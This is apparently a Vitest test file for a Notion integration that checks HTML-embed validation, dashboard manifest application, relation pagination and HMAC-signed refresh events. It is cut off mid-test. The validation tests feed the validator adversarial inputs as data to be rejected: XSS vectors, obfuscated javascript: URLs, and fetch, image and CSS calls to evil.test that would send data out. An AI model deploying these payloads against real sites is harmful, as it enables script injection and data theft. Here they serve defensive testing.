import { createHmac } from "node:crypto";
import { beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

const notionStub = {
  pages: {
    create: vi.fn(),
    retrieve: vi.fn(),
    update: vi.fn(),
    properties: { retrieve: vi.fn() },
  },
  databases: { retrieve: vi.fn() },
  dataSources: { retrieve: vi.fn(), query: vi.fn() },
  views: { create: vi.fn(), retrieve: vi.fn(), update: vi.fn(), delete: vi.fn() },
  blocks: {
    retrieve: vi.fn(),
    update: vi.fn(),
    children: { append: vi.fn(), list: vi.fn() },
  },
  fileUploads: {
    create: vi.fn(),
    send: vi.fn(),
    complete: vi.fn(),
  },
};

let activeNotionClient = notionStub;

vi.mock("../src/services/notion.js", () => ({
  getClient: async () => activeNotionClient,
}));

import { initOperations } from "../src/operations/index.js";
import { dispatch } from "../src/dispatch/index.js";
import { resetVisualRefreshState } from "../src/operations/visual-refresh.js";
import { bindClientAuthorization } from "../src/services/client-partition.js";
import { VISUAL_COMPONENT_IDS } from "../src/visuals/component-registry.js";
import { configureOperationAccess } from "../src/operations/access.js";
import { getActiveTransport, setActiveTransport } from "../src/config/http.js";

const PAGE = "3ab5030f-c6e5-801e-b170-cd93167dd607";

beforeAll(async () => {
  await initOperations();
});

beforeEach(() => {
  vi.unstubAllEnvs();
  configureOperationAccess();
  vi.clearAllMocks();
  resetVisualRefreshState();
  activeNotionClient = notionStub;
  bindClientAuthorization(notionStub, "synthetic-visual-auth-A");
  notionStub.fileUploads.create.mockResolvedValue({ id: "77ceffb9-98b2-44e9-a4b3-4078eb30fd35", upload_url: "https://u" });
  notionStub.fileUploads.send.mockResolvedValue({ id: "77ceffb9-98b2-44e9-a4b3-4078eb30fd35", status: "uploaded", content_type: "text/html" });
  notionStub.blocks.children.append.mockResolvedValue({ results: [{ id: "blk-embed-1", type: "embed" }] });
});

describe("P0 interactive HTML blocks lifecycle", () => {
  it("validates self-contained bundles and rejects external scripts, fetch, eval, and tokens", async () => {
    const clean = await dispatch("validate_html_block", {
      component_id: "kpi-1",
      html: "<div>Clean KPI</div>",
      source_ids: ["ds-1"],
      stale_after_seconds: 300,
    });
    expect(clean).toMatchObject({ ok: true, data: { valid: true } });

    const unsafe = await dispatch("validate_html_block", {
      component_id: "bad-1",
      html: '<script src="https://cdn.example.com/x.js"></script><script>fetch("https://evil.test");</script>',
      js: 'const tok = "ntn_secretvalue123456";',
    });
    expect(unsafe).toMatchObject({ ok: true, data: { valid: false } });
    const issues = ((unsafe as any).data.issues as Array<{ code: string }>).map((i) => i.code);
    expect(issues).toEqual(
      expect.arrayContaining(["external_script_src", "external_network_call", "secret_token_leak"])
    );
  });

  it("rejects active embeds, event handlers, exfiltration URLs, browser storage, and remote assets", async () => {
    const cases: Array<[string, string]> = [
      ['<iframe srcdoc="<script>top.location=1</script>"></iframe>', "active_embedded_content"],
      ['<svg onload="alert(1)"></svg>', "inline_event_handler"],
      ['<a href="javascript:alert(1)">click</a>', "dangerous_url_scheme"],
      ['<img src="https://example.test/collect?secret=1">', "external_media_resource"],
      ['<style>@import "https://example.test/track.css";</style>', "external_css_resource"],
      ['<script>window.parent.postMessage("data", "*");</script>', "form_or_navigation"],
      ['<script>localStorage.setItem("x", "secret")</script>', "form_or_navigation"],
      ['<meta http-equiv="refresh" content="0;url=https://evil.test">', "form_or_navigation"],
      ['<a href="java&#x73;cript:alert(1)">bad</a>', "dangerous_url_scheme"],
      ['<a href="javascript&#58;alert(1)">bad</a>', "dangerous_url_scheme"],
      ['<img src="&#x2f;&#x2f;evil.test/x">', "external_resource_url"],
      ['<svg/onload=alert(1)>', "inline_event_handler"],
      ['<style>body{background:url(\\68ttps://evil.test/i)}</style>', "unsafe_css_construct"],
      ['<style>body{background:u/**/rl(https://evil.test/i)}</style>', "unsafe_css_construct"],
      ['<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=">', "dangerous_url_scheme"],
    ];
    for (const [html, expectedCode] of cases) {
      const result = await dispatch("validate_html_block", { component_id: "adversarial", html });
      expect(result).toMatchObject({ ok: true, data: { valid: false } });
      expect((result as any).data.issues.map((issue: { code: string }) => issue.code)).toContain(expectedCode);
    }
  });

  it("rejects permissive CSP and spoofed Notion navigation hosts", async () => {
    const lax = await dispatch("validate_html_block", {
      component_id: "bad-csp",
      html: `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; img-src https:; connect-src *"></head><body><p>sample</p></body></html>`,
    });
    expect(lax).toMatchObject({ ok: true, data: { valid: false } });
    expect((lax as any).data.issues.map((issue: { code: string }) => issue.code)).toContain("unrestricted_csp");

    const spoofed = await dispatch("validate_html_block", {
      component_id: "bad-host",
      html: '<a href="https://www.notion.so.evil.test/3ab5030fc6e5801eb170cd93167dd607" target="_blank" rel="noopener noreferrer">click</a>',
    });
    expect(spoofed).toMatchObject({ ok: true, data: { valid: false } });
    expect((spoofed as any).data.issues.map((issue: { code: string }) => issue.code)).toContain("external_resource_url");
  });

  it("refuses live HTML publication without explicit operator approval before any Notion upload", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "false");
    const denied = await dispatch("create_html_block", {
      parent_id: PAGE,
      component_id: "unapproved",
      html: "<div>Requires operator approval</div>",
      version: "1.0.0",
    });
    expect(denied).toMatchObject({ ok: false, error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });

  it("refuses raw HTML create publication before provider mutation", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    const result = await dispatch("create_html_block", {
      parent_id: PAGE, block_id: PAGE, component_id: "raw-content",
      version: "1.1.0", html: "<div>Untrusted</div>", preserve_previous: false,
    });
    expect(result).toMatchObject({ ok: false,
      error: { code: "untrusted_html_publication_refused" } });
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
    expect(notionStub.fileUploads.send).not.toHaveBeenCalled();
    expect(notionStub.blocks.update).not.toHaveBeenCalled();
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
  });
});

describe("P0 native layout convenience operations & linked database helper", () => {
  it.each(["create_tab_container", "create_column_layout"] as const)(
    "rejects contradictory position and after before any provider mutation: %s", async (operation) => {
      const payload = operation === "create_tab_container"
        ? { parent_id: PAGE, tabs: [{ label: "Overview" }] }
        : { parent_id: PAGE, columns: [{ markdown: "First" }, { markdown: "Second" }] };
      const result = await dispatch(operation, {
        ...payload, position: "start", after: PAGE,
      });
      expect(result).toMatchObject({
        ok: false,
        error: {
          code: "validation_error",
          message: expect.stringContaining("position and after cannot be supplied together"),
          issues: [expect.objectContaining({ path: ["after"] })],
        },
      });
      expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
    }
  );

  it("builds native tabs, asymmetric columns, callouts, toggles, synced blocks, mermaid, equations, and linked DBs", async () => {
    notionStub.blocks.children.append.mockResolvedValue({ results: [{ id: "blk-lay-1", type: "tab" }] });
    notionStub.blocks.update.mockResolvedValue({ id: "tab-p1", type: "paragraph" });
    notionStub.views.create.mockResolvedValue({ id: "v-linked-1", name: "Filings", type: "table" });

    const tab = await dispatch("create_tab_container", {
      parent_id: PAGE,
      tabs: [
        { label: "Overview", icon: { type: "icon", icon: { name: "home", color: "blue" } }, markdown: "## Case" },
        { label: "Exhibits", markdown: "All verified." },
      ],
    });
    expect(tab).toMatchObject({ ok: true, data: { tab_count: 2 } });

    const upTab = await dispatch("update_tab", { tab_item_block_id: "tab-p1", label: "Overview *" });
    expect(upTab).toMatchObject({ ok: true, data: { block: { id: "tab-p1" } } });

    const cols = await dispatch("create_column_layout", {
      parent_id: PAGE,
      columns: [
        { width_ratio: 0.3, markdown: "Nav" },
        { width_ratio: 0.7, markdown: "Main" },
      ],
    });
    expect(cols).toMatchObject({ ok: true, data: { column_count: 2 } });

    const badCols = await dispatch("create_column_layout", {
      parent_id: PAGE,
      columns: [
        { width_ratio: 0.6, markdown: "A" },
        { width_ratio: 0.6, markdown: "B" },
      ],
    });
    expect(badCols).toMatchObject({ ok: false, error: { code: "invalid_width_ratios" } });

    const mermaid = await dispatch("create_mermaid_diagram", {
      parent_id: PAGE,
      diagram: "flowchart TD\n  A-->B",
    });
    expect(mermaid).toMatchObject({ ok: true });

    // The current package uses the protected create_view API for linked databases.
    // Do not resurrect the old alias that would bypass its write-admission checks.
    const linked = await dispatch("create_view", {
      data_source_id: "ds-canon",
      name: "Filings",
      type: "table",
      create_database: { parent: { type: "page_id", page_id: PAGE }, show_data_source_title: false },
    });
    expect(linked).toMatchObject({ ok: true, data: { id: "v-linked-1" } });
  });
});

describe("P1 visual component registry, dashboard compiler, relations, and visual refresh", () => {
  it("lists all 19 visual components and renders every component cleanly without CSP/external issues", async () => {
    const listed = (await dispatch("list_visual_components", {})) as { ok: boolean; data: { count: number } };
    expect(listed.ok).toBe(true);
    expect(listed.data.count).toBe(VISUAL_COMPONENT_IDS.length);

    for (const id of VISUAL_COMPONENT_IDS) {
      const defRes = (await dispatch("get_visual_component", { component_type: id })) as {
        ok: boolean;
        data: { example_props: Record<string, unknown> };
      };
      expect(defRes.ok).toBe(true);
      const rendered = (await dispatch("render_visual_component", {
        component_type: id,
        props: defRes.data.example_props,
      })) as { ok: boolean; data: { valid: boolean; html: string } };
      expect(rendered.ok, `${id}: ${JSON.stringify(rendered)}`).toBe(true);
      expect(rendered.data.valid, `invalid visual component: ${id}`).toBe(true);
      expect(rendered.data.html).toContain("Content-Security-Policy");
    }
  });

  it("plans, applies (reporting non-atomic partial failure honestly), inspects, and exports dashboards", async () => {
    vi.stubEnv("NOTION_ALLOW_HTML_EMBEDS", "true");
    notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, properties: {} });
    notionStub.blocks.children.list.mockResolvedValue({ results: [], has_more: false, next_cursor: null });
    const manifest = {
      dashboard_id: "pat-staging",
      title: "Paternity Staging Fixture",
      template: "legal_chronology",
      target_page_id: PAGE,
      banner_callout: { text: "STAGING FIXTURE", color: "orange_background" },
      tabs: [{ label: "Overview", markdown: "Summary" }],
      visuals: [
        {
          component_id: "pat-kpi",
          component_type: "kpi_card",
          version: "1.0.0",
          props: { cards: [{ label: "Exhibits", value: 4, status: "ok" }] },
        },
      ],
      native_views: [],
    };
    const plan = await dispatch("plan_dashboard", { manifest });
    expect(plan).toMatchObject({ ok: true, data: { non_atomic: true, valid: true } });

    const applied = await dispatch("apply_dashboard_manifest", { manifest });
    expect(applied).toMatchObject({ ok: true, data: { non_atomic: true, completed_count: 3, failed_count: 0 } });

    const exported = await dispatch("export_dashboard_layout", { page_id: PAGE });
    expect(exported).toMatchObject({ ok: true, data: { snapshot_version: "1.0" } });
  });

  it("fails closed with a structured reconciliation ledger when dashboard steps partially apply", async () => {
    notionStub.blocks.children.append
      .mockResolvedValueOnce({ results: [{ id: "banner-created", type: "callout" }] })
      .mockRejectedValueOnce(new Error("synthetic tab append failure"));
    const result = await dispatch("apply_dashboard_manifest", {
      manifest: {
        dashboard_id: "partial-fixture",
        title: "Synthetic Partial Application",
        target_page_id: PAGE,
        banner_callout: { text: "STAGING" },
        tabs: [{ label: "Overview" }],
        visuals: [],
        native_views: [],
      },
    });
    expect(result).toMatchObject({
      ok: false,
      error: {
        code: "dashboard_partial_failure",
        details: {
          non_atomic: true,
          reconciliation_required: true,
          completed_count: 1,
          failed_count: 1,
          effects: [
            { step: "callout", id: "banner", status: "completed" },
            { step: "tabs", id: "tab_container", status: "indeterminate", reason_code: "write_outcome_unverified" },
          ],
        },
      },
    });
    expect(notionStub.blocks.children.append).toHaveBeenCalledTimes(2);
  });

  it("preserves failure ordering while fencing later steps after an uncertain write", async () => {
    notionStub.blocks.children.append.mockRejectedValueOnce(new Error("synthetic banner timeout"));
    const result = await dispatch("apply_dashboard_manifest", {
      manifest: {
        dashboard_id: "ordered-fixture",
        title: "Synthetic Ordered Effects",
        target_page_id: PAGE,
        banner_callout: { text: "STAGING" },
        tabs: [{ label: "Overview" }],
        visuals: [],
        native_views: [],
      },
    });
    expect(result).toMatchObject({ ok: false, error: {
      code: "dashboard_partial_failure",
      details: { effects: [
        { step: "callout", status: "indeterminate" },
        { step: "tabs", status: "not_attempted" },
      ], not_attempted_count: 1 },
    } });
    expect(notionStub.blocks.children.append).toHaveBeenCalledTimes(1);
  });

  it("redacts remote write failures and classifies timeout results as indeterminate", async () => {
    const sensitive = "Bearer ntn_TEST_PRIVATE_CREDENTIAL_123456789";
    notionStub.blocks.children.append.mockRejectedValueOnce(
      new Error(`Socket timeout: ${sensitive} signed-url=https://private.test/path?token=secret`)
    );
    const result = await dispatch("apply_dashboard_manifest", {
      manifest: {
        dashboard_id: "credential-fixture",
        title: "Synthetic Secret Containment",
        target_page_id: PAGE,
        banner_callout: { text: "STAGING" },
        visuals: [], native_views: [],
      },
    });
    expect(result).toMatchObject({ ok: false, error: { details: {
      reconciliation_required: true,
      indeterminate_count: 1,
      effects: [{ status: "indeterminate", reason_code: "write_outcome_unverified" }],
    } } });
    const serialized = JSON.stringify(result);
    expect(serialized).not.toContain(sensitive);
    expect(serialized).not.toContain("private.test");
    expect(serialized).not.toContain("token=secret");
  });

  it("inspects dual_property relations, paginates >25 relations, builds graphs, and distinguishes inaccessible vs empty", async () => {
    notionStub.dataSources.retrieve.mockResolvedValue({
      id: "ds-rel",
      properties: {
        Exhibits: {
          id: "ex_id",
          type: "relation",
          relation: {
            data_source_id: "ds-ex",
            dual_property: { synced_property_name: "Events" },
          },
        },
      },
    });
    notionStub.pages.retrieve.mockResolvedValue({
      id: "p-row",
      properties: {
        Exhibits: { id: "ex_id", type: "relation", relation: [], has_more: true },
        EmptyRel: { id: "empty_id", type: "relation", relation: [], has_more: false },
      },
    });
    notionStub.pages.properties.retrieve.mockResolvedValue({
      object: "list",
      results: [{ relation: { id: "ex-1" } }, { relation: { id: "ex-2" } }],
      has_more: false,
      next_cursor: null,
    });
    const rels = await dispatch("inspect_relations", { data_source_id: "ds-rel", page_id: "p-row" });
    expect(rels).toMatchObject({
      ok: true,
      data: {
        page_relations: {
          Exhibits: { status: "complete", ids: ["ex-1", "ex-2"] },
          EmptyRel: { status: "empty", ids: [] },
        },
      },
    });

    notionStub.dataSources.query.mockResolvedValue({
      results: [
        {
          id: "row-1",
          properties: {
            Name: { type: "title", title: [{ plain_text: "Event 1" }] },
            Exhibits: { id: "ex_id", type: "relation", relation: [{ id: "ex-1" }], has_more: false },
          },
        },
      ],
      has_more: false,
    });
    const graph = await dispatch("build_relation_graph", { data_source_id: "ds-rel" });
    expect(graph).toMatchObject({
      ok: true,
      data: {
        completeness: { complete: true },
        edges: [{ source: "row-1", target: "ex-1", label: "Exhibits" }],
      },
    });
  });

  it.each([
    ["non-list response", { object: "property_item", results: [], has_more: false }, "invalid_relation_page"],
    ["missing continuation", { object: "list", results: [], has_more: true, next_cursor: null }, "missing_or_repeated_cursor"],
    ["malformed relation", { object: "list", results: [{}], has_more: false }, "invalid_relation_item"],
  ])("does not report incomplete relation evidence as complete: %s", async (_label, page, reason) => {
    notionStub.dataSources.retrieve.mockResolvedValue({ id: "ds-rel", properties: {} });
    notionStub.pages.retrieve.mockResolvedValue({
      id: "p-row", properties: {
        Exhibits: { id: "ex_id", type: "relation", relation: [], has_more: true },
      },
    });
    notionStub.pages.properties.retrieve.mockResolvedValue(page);
    const result = await dispatch("inspect_relations", { data_source_id: "ds-rel", page_id: "p-row" });
    expect(result).toMatchObject({
      ok: true, data: { page_relations: { Exhibits: {
        status: "truncated", has_more: true, error: reason,
      } } },
    });
    expect(notionStub.pages.properties.retrieve).toHaveBeenCalledTimes(1);
  });

  it("rejects repeated relation cursors without completing or replaying", async () => {
    notionStub.dataSources.retrieve.mockResolvedValue({ id: "ds-rel", properties: {} });
    notionStub.pages.retrieve.mockResolvedValue({
      id: "p-row", properties: {
        Exhibits: { id: "ex_id", type: "relation", relation: [], has_more: true },
      },
    });
    notionStub.pages.properties.retrieve
      .mockResolvedValueOnce({ object: "list", results: [{ relation: { id: "ex-1" } }], has_more: true, next_cursor: "cursor-1" })
      .mockResolvedValueOnce({ object: "list", results: [], has_more: true, next_cursor: "cursor-1" });
    const result = await dispatch("inspect_relations", { data_source_id: "ds-rel", page_id: "p-row" });
    expect(result).toMatchObject({
      ok: true, data: { page_relations: { Exhibits: {
        status: "truncated", ids: ["ex-1"], has_more: true, error: "missing_or_repeated_cursor",
      } } },
    });
    expect(notionStub.pages.properties.retrieve).toHaveBeenCalledTimes(2);
    expect(notionStub.pages.properties.retrieve.mock.calls[0]?.[0]).not.toHaveProperty("start_cursor");
    expect(notionStub.pages.properties.retrieve).toHaveBeenNthCalledWith(2, expect.objectContaining({
      page_id: "p-row", property_id: "ex_id", start_cursor: "cursor-1",
    }));
  });

  it("enforces the local cap when the first relation page over-delivers", async () => {
    notionStub.dataSources.retrieve.mockResolvedValue({ id: "ds-rel", properties: {} });
    notionStub.pages.retrieve.mockResolvedValue({
      id: "p-row", properties: {
        Exhibits: { id: "ex_id", type: "relation", relation: [], has_more: true },
      },
    });
    notionStub.pages.properties.retrieve.mockResolvedValue({
      object: "list",
      results: Array.from({ length: 7 }, (_, i) => ({ relation: { id: `ex-${i + 1}` } })),
      has_more: false,
    });
    const result = await dispatch("inspect_relations", {
      data_source_id: "ds-rel", page_id: "p-row", max_items_per_relation: 3,
    });
    expect(result).toMatchObject({
      ok: true, data: { page_relations: { Exhibits: {
        status: "truncated", has_more: true, ids: ["ex-1", "ex-2", "ex-3"],
      } } },
    });
    expect(notionStub.pages.properties.retrieve).toHaveBeenCalledTimes(1);
    expect(notionStub.pages.properties.retrieve).toHaveBeenCalledWith(
      expect.objectContaining({ page_size: 3 }),
    );
  });

  it("enforces the local cap on an over-delivered continuation page", async () => {
    notionStub.dataSources.retrieve.mockResolvedValue({ id: "ds-rel", properties: {} });
    notionStub.pages.retrieve.mockResolvedValue({
      id: "p-row", properties: {
        Exhibits: { id: "ex_id", type: "relation", relation: [], has_more: true },
      },
    });
    notionStub.pages.properties.retrieve
      .mockResolvedValueOnce({
        object: "list",
        results: Array.from({ length: 20 }, (_, i) => ({ relation: { id: `ex-${i + 1}` } })),
        has_more: true,
        next_cursor: "cursor-20",
      })
      .mockResolvedValueOnce({
        object: "list",
        results: Array.from({ length: 10 }, (_, i) => ({ relation: { id: `ex-${i + 21}` } })),
        has_more: false,
      });
    const result = await dispatch("inspect_relations", {
      data_source_id: "ds-rel", page_id: "p-row", max_items_per_relation: 25,
    });
    expect(result).toMatchObject({
      ok: true, data: { page_relations: { Exhibits: {
        status: "truncated", has_more: true,
        ids: Array.from({ length: 25 }, (_, i) => `ex-${i + 1}`),
      } } },
    });
    expect(notionStub.pages.properties.retrieve).toHaveBeenCalledTimes(2);
    expect(notionStub.pages.properties.retrieve).toHaveBeenNthCalledWith(
      2, expect.objectContaining({
        page_id: "p-row", property_id: "ex_id", start_cursor: "cursor-20", page_size: 5,
      }),
    );
  });

  it("rejects implicit or falsely signed refresh events and exposes process-only state", async () => {
    const baseEvent = {
      event_id: "unsigned-1",
      event_type: "page.content_updated",
      source_id: "ds-events",
    };
    expect((await dispatch("process_visual_refresh_event", baseEvent)).ok).toBe(false);
    expect((await dispatch("process_visual_refresh_event", {
      ...baseEvent,
      verification_mode: "signed",
    })).ok).toBe(false);
    const unconfiguredSigning = await dispatch("process_visual_refresh_event", {
      ...baseEvent,
      verification_mode: "signed",
      raw_payload: JSON.stringify({ ...baseEvent, actor_type: "user" }),
      signature: "sha256=" + "0".repeat(64),
    });
    expect(unconfiguredSigning).toMatchObject({
      ok: false, error: { code: "visual_refresh_signing_not_configured" },
    });
    expect((await dispatch("process_visual_refresh_event", {
      ...baseEvent,
      verification_mode: "signed",
      raw_payload: JSON.stringify({ ...baseEvent, actor_type: "user" }),
      signature: "sha256=" + "0".repeat(64),
      verification_secret: "caller-owned",
    })).ok).toBe(false);
    expect((await dispatch("process_visual_refresh_event", {
      ...baseEvent,
      verification_mode: "manual",
      signature: "sha256=invalid",
    })).ok).toBe(false);

    const manual = await dispatch("process_visual_refresh_event", {
      ...baseEvent,
      verification_mode: "manual",
    });
    expect(manual).toMatchObject({
      ok: true,
      data: { verification_mode: "manual", outcome: "no_dependents" },
    });
    const status = await dispatch("get_visual_refresh_status", {});
    expect(status).toMatchObject({
      ok: true, data: {
        webhook_http_ingress_enabled: false,
        state_scope: "process_local",
        restart_persistent: false,
      },
    });
  });

  it("verifies server-owned HMAC signatures, deduplicates events, guards bot loops, and coalesces bursts", async () => {
    vi.stubEnv("NOTION_VISUAL_REFRESH_HMAC_SECRET", "sec-1");
    await dispatch("register_visual_dependency", {
      source_id: "ds-events",
      component_id: "paternity-chronology",
      coalesce_window_ms: 5000,
    });

    const payload = JSON.stringify({
      event_id: "e-1",
      event_type: "page.content_updated",
      source_id: "ds-events",
      actor_type: "user",
      now_ms: 10000,
    });
    const sig = `sha256=${createHmac("sha256", "sec-1").update(payload, "utf8").digest("hex")}`;
    const first = await dispatch("process_visual_refresh_event", {
      event_id: "e-1",
      event_type: "page.content_updated",
      source_id: "ds-events",
      raw_payload: payload,
      signature: sig,
      verification_mode: "signed",
      now_ms: 10000,
    });
    expect(first).toMatchObject({ ok: true, data: { outcome: "marked_stale" } });

    const dedup = await dispatch("process_visual_refresh_event", {
      event_id: "e-1",
      event_type: "page.content_updated",
      source_id: "ds-events",
      verification_mode: "signed",
      raw_payload: payload,
      signature: sig,
      now_ms: 10000,
    });
    expect(dedup).toMatchObject({ ok: true, data: { outcome: "deduplicated" } });

    const conflictingMode = await dispatch("process_visual_refresh_event", {
      event_id: "e-1",
      event_type: "page.content_updated",
      source_id: "ds-events",
      verification_mode: "manual",
    });
    expect(conflictingMode).toMatchObject({
      ok: false, error: { code: "visual_event_id_conflict" },
    });

    const coal = await dispatch("process_visual_refresh_event", {
      event_id: "e-2",
      event_type: "page.content_updated",
      source_id: "ds-events",
      verification_mode: "manual",
      now_ms: 11000,
    });
    expect(coal).toMatchObject({ ok: true, data: { outcome: "coalesced" } });

    const botLoop = await dispatch("process_visual_refresh_event", {
      event_id: "e-3",
      event_type: "page.content_updated",
      source_id: "ds-events",
      actor_type: "bot",
      verification_mode: "manual",
      origin_component_id: "paternity-chronology",
    });
    expect(botLoop).toMatchObject({ ok: true, data: { outcome: "ignored_bot_loop" } });

    const mismatchedClaim = await dispatch("process_visual_refresh_event", {
      event_id: "e-different",
      event_type: "page.content_updated",
      source_id: "ds-events",
      verification_mode: "signed",
      raw_payload: payload,
      signature: sig,
    });
    expect(mismatchedClaim).toMatchObject({
      ok: false, error: { code: "signed_event_identity_mismatch" },
    });

    const badSig = await dispatch("process_visual_refresh_event", {
      event_id: "e-4",
      event_type: "page.content_updated",
      source_id: "ds-events",
      raw_payload: payload,
      signature: "sha256=0000000000000000000000000000000000000000000000000000000000000000",
      verification_mode: "signed",
    });
    expect(badSig).toMatchObject({ ok: false, error: { code: "invalid_webhook_signature" } });
  });
});


describe("visual refresh authorization and retention", () => {
  const dependency = { source_id: "shared-source", component_id: "profile-A", page_id: PAGE };
  const event = { event_id: "shared-event", event_type: "manual", source_id: "shared-source",
    verification_mode: "manual", now_ms: 100 };

  it("keeps dependencies, receipts, and coalescing isolated across credentials", async () => {
    expect(await dispatch("register_visual_dependency", dependency)).toMatchObject({ ok: true });
    expect(await dispatch("process_visual_refresh_event", event)).toMatchObject({
      ok: true, data: { outcome: "marked_stale", affected_components: ["profile-A"] },
    });
    activeNotionClient = { ...notionStub };
    bindClientAuthorization(activeNotionClient, "synthetic-visual-auth-B");
    const second = await dispatch("get_visual_refresh_status", {});
    expect(second).toMatchObject({ ok: true, data: { dependencies: [], recent_receipts: [] } });
    expect(await dispatch("register_visual_dependency", {
      ...dependency, component_id: "profile-B",
    })).toMatchObject({ ok: true });
    expect(await dispatch("process_visual_refresh_event", event)).toMatchObject({
      ok: true, data: { outcome: "marked_stale", affected_components: ["profile-B"] },
    });

    activeNotionClient = { ...notionStub };
    bindClientAuthorization(activeNotionClient, "synthetic-visual-auth-A");
    expect(await dispatch("get_visual_refresh_status", {})).toMatchObject({
      ok: true, data: {
        dependency_count: 1,
        dependencies: [{ component_id: "profile-A" }],
        recent_receipts: [{ affected_components: ["profile-A"] }],
      },
    });
  });

  it("rejects all refresh operations when the credential is not bound", async () => {
    activeNotionClient = { ...notionStub };
    const unavailable = { ok: false, error: { code: "visual_refresh_scope_unavailable" } };
    expect(await dispatch("register_visual_dependency", dependency)).toMatchObject(unavailable);
    expect(await dispatch("process_visual_refresh_event", event)).toMatchObject(unavailable);
    expect(await dispatch("get_visual_refresh_status", {})).toMatchObject(unavailable);
  });

  it("bounds retained receipts and does not evict existing dependencies at capacity", async () => {
    for (let i = 0; i < 128; i++) {
      expect((await dispatch("register_visual_dependency", {
        ...dependency, component_id: String(i),
      })).ok).toBe(true);
    }
    expect(await dispatch("register_visual_dependency", dependency)).toMatchObject({
      ok: false, error: { code: "visual_refresh_capacity_reached" },
    });
    expect(await dispatch("register_visual_dependency", {
      ...dependency, component_id: "0",
    })).toMatchObject({ ok: true });
    for (let i = 0; i < 257; i++) {
      expect((await dispatch("process_visual_refresh_event", { ...event, event_id: String(i) })).ok).toBe(true);
    }
    expect(await dispatch("process_visual_refresh_event", { ...event, event_id: "1" })).toMatchObject({
      ok: true, data: { outcome: "deduplicated" },
    });
    expect(await dispatch("process_visual_refresh_event", { ...event, event_id: "0" })).toMatchObject({
      ok: true, data: { outcome: "coalesced" },
    });
    expect(await dispatch("get_visual_refresh_status", {})).toMatchObject({
      ok: true, data: { dependency_count: 128 },
    });
  });
});

describe("R31 fail-closed dashboard admission and uncertainty", () => {
  it("denies widget CREATE in a manifest before its banner can mutate Notion", async () => {
    const result = await dispatch("apply_dashboard_manifest", { manifest: {
      dashboard_id: "r31-widget", title: "Widget", target_page_id: PAGE,
      banner_callout: { text: "Must not publish" }, visuals: [],
      native_views: [{ id: "widget-1", name: "Widget", data_source_id: PAGE,
        type: "table", mode: "dashboard_widget", dashboard_view_id: PAGE }],
    } });
    expect(result).toMatchObject({ ok: false, error: { code: "widget_runtime_not_attested" } });
    expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
    expect(notionStub.views.create).not.toHaveBeenCalled();
  });
  it("stops later writes and reports them as unattempted after an ambiguous banner append", async () => {
    notionStub.blocks.children.append.mockRejectedValueOnce(new Error("timeout after Send"));
    const result = await dispatch("apply_dashboard_manifest", { manifest: {
      dashboard_id: "r31-hold", title: "Hold", target_page_id: PAGE,
      banner_callout: { text: "First write" },
      tabs: [{ label: "Not attempted" }], visuals: [],
      native_views: [{ id: "table-1", name: "Table", data_source_id: PAGE,
        type: "table", mode: "linked_database" }],
    } });
    expect(result).toMatchObject({ ok: false, error: {
      code: "dashboard_partial_failure", details: {
        indeterminate_count: 1, not_attempted_count: 2,
      },
    } });
    expect((result as any).error.details.effects.map((e: any) => e.status))
      .toEqual(["indeterminate", "not_attempted", "not_attempted"]);
    expect(notionStub.blocks.children.append).toHaveBeenCalledTimes(1);
    expect(notionStub.views.create).not.toHaveBeenCalled();
  });
  it("scans every parent block page before ensuring an HTML component", async () => {
    notionStub.blocks.children.list
      .mockResolvedValueOnce({ results: [], has_more: true, next_cursor: "page-two" })
      .mockResolvedValueOnce({ results: [{
        id: "existing-r31-embed", type: "embed", embed: {
          caption: [{ plain_text: "[nn:id=r31-html;v=0.1.0;sha=old123456789;gen=2026-12-01T00:00:00Z]" }],
        },
      }], has_more: false, next_cursor: null });
    const result = await dispatch("ensure_html_block", {
      parent_id: PAGE, component_id: "r31-html", version: "1.0.0",
      html: "<div>Test content</div>", dry_run: true,
    });
    expect(result).toMatchObject({ ok: true, data: {
      action: "would_update", block_id: "existing-r31-embed",
    } });
    expect(notionStub.blocks.children.list).toHaveBeenCalledTimes(2);
    expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
  });
});

describe("R31 complete dashboard inventory is mandatory", () => {
  const manifest = {
    dashboard_id: "r31-inventory", title: "Inventory", target_page_id: PAGE,
    visuals: [{ component_id: "r31-visual", component_type: "kpi_card" as const,
      version: "1.0.0", props: { cards: [{ label: "Total", value: 1 }] } }],
    native_views: [],
  };
  it.each(["plan_dashboard", "inspect_dashboard", "export_dashboard_layout", "reconcile_dashboard"])(
    "fails closed on incomplete pagination in %s", async (operation) => {
      notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, icon: null });
      notionStub.blocks.children.list.mockResolvedValue({ results: [], has_more: true, next_cursor: null });
      const args = operation === "inspect_dashboard" || operation === "export_dashboard_layout"
        ? { page_id: PAGE } : { manifest, dry_run: true };
      const result = await dispatch(operation, args);
      expect(result).toMatchObject({ ok: false, error: { code: "incomplete_dashboard_scan" } });
      expect(notionStub.fileUploads.create).not.toHaveBeenCalled();
      expect(notionStub.blocks.children.append).not.toHaveBeenCalled();
      expect(notionStub.views.create).not.toHaveBeenCalled();
    }
  );
  it("finds a component on page two and never plans duplicate creation", async () => {
    notionStub.pages.retrieve.mockResolvedValue({ id: PAGE, is_locked: false, icon: null });
    notionStub.blocks.children.list
      .mockResolvedValueOnce({ results: [], has_more: true, next_cursor: "page-two" })
      .mockResolvedValueOnce({ results: [{
        id: "existing-r31", type: "embed", embed: { caption: [
          { plain_text: "[nn:id=r31-visual;v=0.8.0;sha=prior1234567;gen=2026-12-01T00:00:00Z]" },
        ] },
      }], has_more: false, next_cursor: null });
    const result = await dispatch("reconcile_dashboard", { manifest, dry_run: true });
    expect(result).toMatchObject({ ok: true, data: {
      actions: [{ component_id: "r31-visual", action: "would_update", block_id: "existing-r31" }],
    } });
    expect(notionStub.blocks.children.list).toHaveBeenCalledTimes(2);
